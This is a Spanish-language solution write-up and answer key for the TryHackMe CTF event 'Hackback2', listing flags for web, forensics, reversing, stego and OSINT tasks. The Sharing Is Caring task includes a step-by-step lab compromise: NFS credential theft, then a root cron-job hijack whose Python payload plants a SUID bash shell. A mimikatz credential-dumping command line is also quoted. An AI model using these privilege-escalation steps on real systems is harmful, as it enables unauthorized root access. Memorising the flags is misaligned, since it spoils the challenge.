# Hackback2

| **Dificultad** | MEDIUM | **Tipo** | CTF (Evento con premios) | **Slug** | `hackback2` |
| **Link** | [TryHackMe](https://tryhackme.com/room/hackback2) | **Sección** | 02 Level Medium | **Fuente** | texto oficial THM + anotaciones propias |
| **Componentes** | Web Exploitation / Forensics / Networking / Reverse Engineering / Steganography / Scripting / OSINT | **Impacto** | Evalúa habilidades multidisciplinares de CTF: web, forense, redes, reversing, estego y OSINT |

---

**Contexto:** Con premios, entrevistas aceleradas, swag y £1,000 en juego, haz tu mejor esfuerzo para resolver tantos desafíos como sea posible. También hay recompensas para los equipos que aprendan algo nuevo. Cuanto más difícil sea la pregunta, más puntos obtienes. Creado por **ben tryhackme**. *With prizes, accelerated interviews, swag and £1,000 up for grabs, do your best to solve as many challenges as possible. There are also rewards for teams that learn something new! The harder the question, the more points you get.*

## Solucionario

### Task 1: Introducción

**Explicación:** Tareas de puesta en marcha del evento: unirse al Slack y Discord, ver el live stream mediante Google Hangouts y leer las reglas (romper una regla resulta en descalificación y/o baneo de HackBack y de la plataforma).

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | Join our Slack and Discord server! | `No answer needed` |
| 2 | Watch the live stream using the Google Hangouts link. | `No answer needed` |
| 3 | Read the rules. Breaking a rule will result in you being disqualified and/or banned from HackBack and the platform. | `No answer needed` |

### Task 2: [Easy] [Web Exploitation] Avengers Blog

**Explicación:** Desafío web con 5 flags guiadas por hints: cookies (`Mmm, cookies.`), response headers (`Response Headers.`), nmap, GoBuster & SQLi, y RCE.

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | What is flag1? (Hint: Mmm, cookies.) | `cookie_secrets` |
| 2 | What is flag2? (Hint: Response Headers.) | `headers_are_important` |
| 3 | What is flag3? (Hint: nmap) | `8fc651a739befc58d450dc48e1f1fd2e` |
| 4 | What is flag4? (Hint: GoBuster & SQLi) | `sanitize_queries_mr_stark` |
| 5 | What is flag5? (Hint: RCE) | `d335e2d13f36558ba1e67969a1718af7` |

### Task 3: [Easy] [Forensics] Plaintext

**Explicación:** Forense de tráfico/red: identificar la IP remota a la que se conectó Bob, el primer comando que ejecutó, y localizar y crackear la contraseña de Tony (Hint: HashCat + rockyou).

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | What is the IP of the remote machine that Bob connected to? | `54.229.180.40` |
| 2 | What command did Bob first run? | `echo 'test' >> hackback123.txt` |
| 3 | Locate and crack Tony's password. What is his plaintext password? (Hint: HashCat + rockyou) | `password123` |

### Task 4: [Insane] [Networking] Borderlands

**Explicación:** Desafío de red multi-capa (AND*/APK, WEB*/webapp, GIT*/git, /var/www, /root router1, UDP, TCP) con flags en los protocolos de límites del laboratorio.

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | AND*, APK | `ANDVOWLDLAS5Q8OQZ2tuIPGcOu2mXk` |
| 2 | WEB*, webapp | `WEBLhvOJAH8d50Z4y5G5g4McG1GMGD` |
| 3 | GIT*, git | `GITtFi80llzs4TxqMWtCotiTZpf0HC` |
| 4 | /var/www | `{FLAG:Webapp:48a5f4bfef44c8e9b34b926051ad35a6}` |
| 5 | /root router1 | `{FLAG:Router1:c877f00ce2b886446395150589166dcd}` |
| 6 | UDP | `{FLAG:UDP:3bb271d020df6cbe599a46d20e9fcb3c}` |
| 7 | TCP | `{FLAG:TCP:8fb04648d6b2bd40af6581942fcf483e}` |

### Task 5: [Easy] [Reverse Engineering] Dysfunctional Pointer

**Explicación:** Binario con puntero de función corrupto; patch de 4 bytes para llamar a `get_flag`. Hint: check the function pointer.

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | What is the flag? (Hint: check the function pointer) | `684DAD9F` |

### Task 6: [Medium] [Reverse Engineering] Checks

**Explicación:** 4 checks en `main`; patch para llamar directo a la función del flag.

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | What is the flag? | `88ED12AC` |

### Task 7: [Easy] [Networking] Sharing Is Caring

**Explicación:** El único servicio expuesto al inicio es **NFS** (rpcbind 111, nfsd 2049, mountd 20048). El export `/mnt/notes *(rw)` contiene `creds.txt` con las credenciales SSH de `andy`. Ya dentro, `sudo` está prohibido, pero `/etc/crontab` ejecuta cada minuto como root un script que **no existe**: `/tmp/cleanup.py`. Como `/tmp` es `1777`, basta crear ese archivo para ejecutar código como root y leer `/root/root.txt`.

**Paso a paso (target `10.80.150.92`):**

1. **Enumeración de puertos y exports NFS:**

   ```bash
   nmap -Pn -sT --open -p 1-10000 10.80.150.92
   # 111/tcp open rpcbind
   # 2049/tcp open nfs

   nmap -Pn -sT -p 111,2049 --script=rpcinfo,nfs-showmount,nfs-ls 10.80.150.92
   # nfs-showmount: /mnt/notes *
   # nfs-ls: /mnt/notes -> creds.txt (74 bytes, root:root, rw-r--r--)
   ```

   En la máquina: `cat /etc/exports` → `/mnt/notes *(rw)` (sin `no_root_squash`, root del cliente se mapea a `nfsnobody`, que es el dueño del directorio `/mnt/notes`).

2. **Lectura del export NFS:** con `nfs-common` instalado en WSL (`apt-get install -y nfs-common`) `showmount -e` funciona, pero `mount -t nfs` devuelve `access denied by server while mounting` / `Invalid argument`. Para no depender del módulo NFS del kernel se usa el cliente mínimo ONC-RPC v2 + NFSv3 de `Task7_Sharing_Is_Caring/nfs_read.py` (abre un puerto origen privilegiado `<1024` y llama `MNT3` → `LOOKUP3` → `READ3`):

   ```powershell
   python Task7_Sharing_Is_Caring\nfs_read.py 10.80.150.92 /mnt/notes
   #   .        fileid=12609535  cookie=10
   #   ..       fileid=12798214  cookie=12
   #   creds.txt fileid=12630976 cookie=512

   python Task7_Sharing_Is_Caring\nfs_read.py 10.80.150.92 /mnt/notes creds.txt --read
   # don't forget these creds:
   # username: andy
   # password: noonewillguessthis123@
   ```

3. **Acceso SSH y user.txt:**

   ```bash
   ssh andy@10.80.150.92        # password: noonewillguessthis123@
   whoami                       # andy
   id                           # uid=1001(andy) gid=1001(andy) groups=1001(andy)
   cat ~/user.txt               # n6MObZNP2daEKBSV
   ```

4. **Escalada a root:** `sudo -l` → *Sorry, user andy may not run sudo*. Revisando tareas programadas:

   ```bash
   cat /etc/crontab
   # * * * * * root /usr/bin/python3 /tmp/cleanup.py >/dev/null 2>&1
   ls -la /tmp/cleanup.py
   # ls: cannot access '/tmp/cleanup.py': No such file or directory
   ls -ld /tmp                  # drwxrwxrwt (sticky, cualquier usuario puede crear archivos)
   ```

   El path a manipular es `/tmp/cleanup.py`. Se escribe el payload (`Task7_Sharing_Is_Caring/cleanup.py`) como `andy`; root lo ejecuta con Python en el próximo minuto:

   ```python
   import os, shutil
   with open("/root/root.txt") as f:
       flag = f.read().strip()
   with open("/tmp/rootflag.txt", "w") as f:
       f.write(flag + "\n")
   os.chmod("/tmp/rootflag.txt", 0o644)
   if not os.path.exists("/tmp/rootbash"):
       shutil.copy2("/bin/bash", "/tmp/rootbash")
       os.chmod("/tmp/rootbash", 0o4755)
   ```

   Carga segura evitando problemas de comillas (base64):

   ```powershell
   $py = Get-Content -Raw 'Task7_Sharing_Is_Caring\cleanup.py'
   $b64 = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($py))
   # En la sesión SSH de andy:
   # echo <b64> | base64 -d > /tmp/cleanup.py
   ```

   Tras esperar como máximo 60 segundos:

   ```bash
   cat /tmp/rootflag.txt        # lsBCJfvExyvPo7rY
   /tmp/rootbash -p -c id       # uid=0(root) gid=0(root) groups=0(root)
   ```

**Scripts de apoyo:** `Task7_Sharing_Is_Caring/nfs_read.py` (cliente NFSv3 sin `nfs-common`) y `Task7_Sharing_Is_Caring/cleanup.py` (payload de cron).

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | What service allows you remotely access files? | `NFS` |
| 2 | What is the name of the file that contains login details? | `creds.txt` |
| 3 | What is the name of the user used to access the system? | `andy` |
| 4 | What is in the user.txt file? | `n6MObZNP2daEKBSV` |
| 5 | What is the full path of the file you need to manipulate to gain root access? | `/tmp/cleanup.py` |
| 6 | What is the content of the /root/root.txt file? | `lsBCJfvExyvPo7rY` |

### Task 8: [Easy] [Forensics] E-Corp Takeover

**Explicación:** Forense de compromiso en Windows con preguntas sobre el momento del compromiso, IP del servidor de actualizaciones malicioso (Hint: local DNS cache), logon fallido de Emily (Hint: audit failure), último logon exitoso, comando de la tarea programada "GameOver", web shell backdoor, último comando de powershell y servidor C2 externo del atacante.

**IP máquina:** `10.80.134.226` | **Acceso:** WinRM 5985 `Administrator` / `letmein123!`

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | When did the compromise take place? | `12/10/2019` (Formato: \*\*/\*\*/\*\*\*\*) |
| 2 | IP of the malicious update server? (Hint: local DNS cache) | `10.2.2.2` (Formato: \*\*.\*.\*.\*) |
| 3 | When did Emily last attempt, but fail, to logon? (Hint: audit failure) | `10/12/2019 7:54:41 PM` (Formato: \*\*/\*\*/\*\*\*\* \*:\*\*:\*\* \*\*) |
| 4 | What user last successfully logged onto the machine? | `john` (Formato: \*\*\*\*) |
| 5 | What command (with arguments) is run from the scheduled task "GameOver"? | `C:\TMP\mim.exe sekurlsa::LogonPasswords > C:\TMP\o.txt` |
| 6 | Whats the name of the web shell backdoor placed on the system? | `index.jsp` (Formato: \*\*\*\*\*.\*\*\*) |
| 7 | What was the last powershell command to run? | `[Pendiente]` |
| 8 | What was the attackers external control and command servers IP? | `10.34.2.3` (Formato: \*\*.\*\*.\*.\*) |

**Avance Task 8 (guardado):** IP `10.80.134.226`. Scripts en `Task8_E-Corp_Takeover\`: `task8_forensics*.py` (4 partes), `task8_verify.py`, `task8_q4q7.py`, `task8_q7_*.py`. Evidencia en `evidence/`: DNS cache, security events, system events, archivos C:\TMP (mim.exe, p.exe, nc.ps1, schtasks-backdoor.ps1, WMIBackdoor.ps1, somethingwindows.dmp), index.jsp. Writeup completo en `Task8_E-Corp_Takeover\Task8_E-Corp_Takeover.md` y cadena de custodia en `CHAIN_OF_CUSTODY.md`.

**Pendientes:** Q2 (IP servidor actualizaciones malicioso, formato `**.*.*.*` — NO es `2.18.238.120`, buscar otra IP en DNS cache) y Q7 (último comando PowerShell, formato `**********.*** ************ ****** **** **`).

### Task 9: [Medium] [Steganography] Now you see me

**Explicación:** 7 flags de esteganografía con hints: exiftool/quien tomó la foto (reverse image search), entropía en GitHub CyberChef, diff de imágenes, mensaje con clave `key=hey iv=seed` ("Think outside the box..."). Pregunta 6: número de empleado cuando entró (Hint: reverse image search).

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | What is flag 1? (Hint: Whoever took that photo?) | `5f4dcc3b5aa765d61d8327deb882cf99` |
| 2 | What is flag 2? (Hint: Entropy on GitHub CyberChef) | `2KCABKCAH` |
| 3 | What is flag 3? | `00a92932a4fd522632cc7a3315ac22c0` |
| 4 | What is flag 4? (Hint: diff) | `HarvardMarkI` |
| 5 | What is flag 5? | `August 11, 1950` |
| 6 | What was his employee number when he first joined? (Hint: reverse image search) | `7` |
| 7 | What is flag 7? Think outside the box... (Hint: key=hey iv=seed) | `[Pendiente]` (Formato: \*\*\*\*\*\*\*\*\*\*) |

**Avance flag 7 (guardado):** en `Task9_Now_you_see_me\Task9_Now_you_see_me.md` está el paso a paso de los 6 flags y la sección «Avances del flag 7»: clave/frase `alwaysThinkoutsideTheBox` hallada en el EXIF `Artist: flag6: alwaysThinkoutsideTheBox` de la captura del tutorial DesKel (`img/deskel_task11_10_exif_flag6.png`), candidato a ciphertext `tEXt Artist = 606896a1f71134052436b737ce3c5fe7` de `stegoHackBack2.png`, y todos los scripts de análisis (`task9_*.py`, `deskel_*.py`) en `Task9_Now_you_see_me\`. Sin descifrado válido todavía.

### Task 10: [Hard] [Web & Networking] Cardboard

**Explicación:** Desafío web & networking con 5 flags. (Formatos de respuesta de 32 caracteres cada uno.)

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | What is flag 1? | `[Pendiente]` |
| 2 | What is flag 2? | `[Pendiente]` |
| 3 | What is flag 3? | `[Pendiente]` |
| 4 | What is flag 4? | `[Pendiente]` |
| 5 | What is flag 5? | `[Pendiente]` |

### Task 11: [Medium] [Networking] Jack and The ELK Stalk

**Explicación:** Elasticsearch 6.4.2 + Kibana 6.4.2 sin autenticación. Flag 1: credenciales en documento del índice `messages` (Elasticsearch 9200). Flag 2: explotación CVE-2019-7609 (Timelion prototype pollution RCE en Kibana 5601) para leer `/root/root.txt`.

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | Find the password in the database | `9Qs58Ol3AXkMWLxiEyUyyf` (Formato: \**********************) |
| 2 | Read the contents of the /root.txt file | `someELKfun` (Formato: \**********) |

**Avance Task 11 (guardado):** IP `10.80.173.184`. Scripts en `Task11_Jack_and_The_ELK_Stalk\`: `elk_enum.py` (enum ES), `elk_dump.txt` (documentos con password `l33tperson`/`9Qs58Ol3AXkMWLxiEyUyyf`), `listener.py` (TCP listener), `cve_2019_7609.py` (exploit LandGrey parcheado), `read_root*.py` (adaptaciones para leer /root/root.txt), `kibana_rce*.py` y `kibana_test*.py` (pruebas de endpoints). Writeup completo en `Task11_Jack_and_The_ELK_Stalk\Task11_Jack_and_The_ELK_Stalk.md`.

**Nota:** Esta máquina/escenario se reutilizó en el **Advent of Cyber 1 (2019), Día 24** (misma resolución: ES sin auth + Kibana CVE-2019-7609 RCE).

### Task 12: [Easy] [Scripting/Linux] Ninja Skills

**Explicación:** 6 preguntas de scripting/filtrado de archivos sobre 10 archivos con nombres aleatorios: dueño del grupo best-group, contenido con IP, hash SHA1 `9d54da7584015647ba052173b84d45e8007eba94`, archivo con 230 líneas, owner ID 502 y ejecutable por todos.

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | Which files are owned by the best-group group? | `D8B3 v2Vb` |
| 2 | Which of these files contain an IP address? | `oiMO` |
| 3 | Which file has the SHA1 hash 9d54da7584015647ba052173b84d45e8007eba94? | `c4ZX` |
| 4 | Which file contains 230 lines? | `bny0` |
| 5 | Which file's owner has an ID of 502? | `X1Uy` |
| 6 | Which file is executable by everyone? | `8V2L` |

### Task 13: [Easy] [Exploit] Credit Rating Shenanigans

**Explicación:** Comprometer la máquina para obtener la flag.

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | Compromise this machine yourself. What is the flag? | `[Pendiente]` |

### Task 14: [OSINT] Sometimes a little is a lot

**Explicación:** OSINT a partir del email `johnson.lola1992@gmail.com`: ubicación vacacional, año de nacimiento, ocupación, teléfono, tiempo en el trabajo actual, fecha de la captura y una mujer famosa en su página web (Hint: reverse image search).

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | Where has Lola gone on holiday? | `San Diego` |
| 2 | What her year of birth? | `1992` |
| 3 | Whats her occupation? | `Professional Photographer` |
| 4 | What phone does she have? | `iPhone X` |
| 5 | How long ago did she start her current job? | `5 years ago` |
| 6 | What is the date of the capture? | `Oct 23rd` |
| 7 | What famous woman does Lola have on her web page? (Hint: reverse image search) | `Ada Lovelace` |

### Task 15: [Medium] [Scripting] Very Secure Protocol

**Explicación:** Desafío de scripting/protocolo: recibir la cadena PRE-AUTH-CONF, crackear el PSK Hash y obtener la flag final del servidor.

| # | Pregunta | Respuesta |
|---|----------|-----------|
| 1 | What is the value of the PRE-AUTH-CONF string you receive? | `[Pendiente]` |
| 2 | What is value of the cracked PSK Hash? | `[Pendiente]` |
| 3 | What is the value of the final flag you received from the server? | `[Pendiente]` |

---

**Metodología:**
1. Introducción: unirse a los canales del evento (Slack/Discord), ver el live stream y leer las reglas.
2. Avengers Blog (Web): inspeccionar cookies, headers de respuesta, escaneo nmap, fuzzing GoBuster, SQLi y RCE.
3. Plaintext (Forensics): analizar capturas de red para IP remota, comandos y hashes crackeados con HashCat + rockyou.
4. Borderlands (Networking): pivoting multi-proto (AND/WEB/GIT/UDP/TCP) para recoger flags en rutas y routers.
5. Dysfunctional Pointer (RE): parchear un puntero de función corrupto (4 bytes) para llamar a `get_flag`.
6. Checks (RE): parchear los 4 checks de `main` para llamar directo a la función del flag.
7. Sharing Is Caring (Networking): enumerar servicios de compartición de archivos, extraer credenciales, escalar a root.
8. E-Corp Takeover (Forensics): timeline de compromiso, DNS cache, audit failures, tarea programada, web shell y C2.
9. Now you see me (Stego): exiftool, CyberChef entropía, diff, reverse image search y descifrado con key/iv.
10. Cardboard (Web & Networking): flags en infraestructura web/red.
11. Jack and The ELK Stalk (Networking): extraer password de BD y root.txt.
12. Ninja Skills (Scripting/Linux): filtrar archivos por grupo, contenido, hash, líneas, UID y permisos.
13. Credit Rating Shenanigans (Exploit): comprometer la máquina.
14. Sometimes a little is a lot (OSINT): investigar email de Lola con técnicas de OSINT/reconocimiento inverso de imágenes.
15. Very Secure Protocol (Scripting): protocolo seguro con PRE-AUTH-CONF, PSK hash y flag final.

**Learning chain:** Checklist del evento → Web (cookies/headers/nmap/gobuster/SQLi/RCE) → Forensics Redes → Borderlands multi-proto → Reversing (puntero + checks) → Networking SMB/NFS → Forensics Windows E-Corp → Steganografía → Web&Networking Cardboard → ELK/DB → Scripting Linux Ninja → Exploit → OSINT Lola → Protocolo seguro

**Lección:** *Un CTF multidisciplinar premia la gestión del tiempo y la cobertura amplia de técnicas: cookies, headers, nmap, SQLi, RCE, forense de red, parcheo de binarios, estego y OSINT. Cuanto más duro el reto, más puntos; pero la constancia en tareas fáciles también construye la base.*

**MITRE ATT&CK:** T1190 - Exploit Public-Facing Application; T1046 - Network Service Discovery; T1059 - Command and Scripting Interpreter; T1003 - OS Credential Dumping; T1203 - Exploitation for Client Execution; T1568 - Dynamic Resolution

**Fuente:** [TryHackMe - Hackback2](https://tryhackme.com/room/hackback2)

---

## ⚠️ Descargo de Responsabilidad (Disclaimer)

Este contenido se presenta exclusivamente con fines académicos y educativos.

**Sin Afiliación:** Este espacio no posee ninguna alianza, asociación, patrocinio ni vinculación oficial con TryHackMe.
**Veracidad de los Datos:** La información aquí contenida tiene un propósito ilustrativo y formativo. Los datos, políticas, precios o características de los servicios mencionados pueden variar y no son decididos por TryHackMe en este contexto.
**Referencia Oficial:** Para obtener información precisa, oficial y actualizada, se recomienda encarecidamente visitar el sitio web oficial de TryHackMe (https://tryhackme.com).
**Uso Ético:** No fomentamos ni nos responsabilizamos por el uso indebido de esta información fuera de fines educativos o profesionales legítimos.
